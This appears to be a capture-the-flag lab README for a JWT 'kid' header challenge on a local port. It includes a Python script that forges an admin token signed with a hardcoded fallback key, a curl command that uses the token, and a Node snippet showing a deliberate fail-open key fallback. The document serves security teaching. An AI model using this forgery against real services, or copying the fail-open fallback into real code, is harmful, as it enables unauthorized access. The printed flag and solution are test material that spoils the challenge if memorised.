# JWT "kid" Header Injection — Hard

**Category:** 07-api
**Flag:** `FLAG{jwt_kid_hard_ok}`

## Objective

`kid` is sanitized now — only letters, digits, hyphens, and
underscores — the path traversal trick is genuinely closed. What
happens when a validly-formatted `kid` just doesn't match any real key?

## Run

```bash
./run.sh   # port 15603
```

## Forging a Token

```python
import json, base64, hmac, hashlib

def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

def forge(payload, secret, kid):
    header = {"alg": "HS256", "typ": "JWT", "kid": kid}
    h = b64url(json.dumps(header).encode())
    p = b64url(json.dumps(payload).encode())
    sig = hmac.new(secret.encode(), (h + '.' + p).encode(), hashlib.sha256).digest()
    return f"{h}.{p}.{b64url(sig)}"

token = forge({"username": "attacker", "role": "admin"}, "dev-fallback-signing-key-v1", "doesnotexist")
print(token)
```

```bash
curl -s http://localhost:15603/api/admin -H "Authorization: Bearer <forged token>"
```

## The Bug

```js
try {
  key = fs.readFileSync(path.join(KEYS_DIR, header.kid), 'utf8');
} catch (e) {
  key = DEFAULT_FALLBACK_KEY;   // 🚨 left in from early development, never removed
}
```

Rejecting a malformed `kid` isn't the same as rejecting one that's
merely unrecognized. The error-handling path for "no such key file"
quietly falls back to a hardcoded development default instead of
failing closed — and that default, once known (leaked, guessed, or
found in an old commit), signs a valid token for any `kid` that
doesn't resolve to a real file.
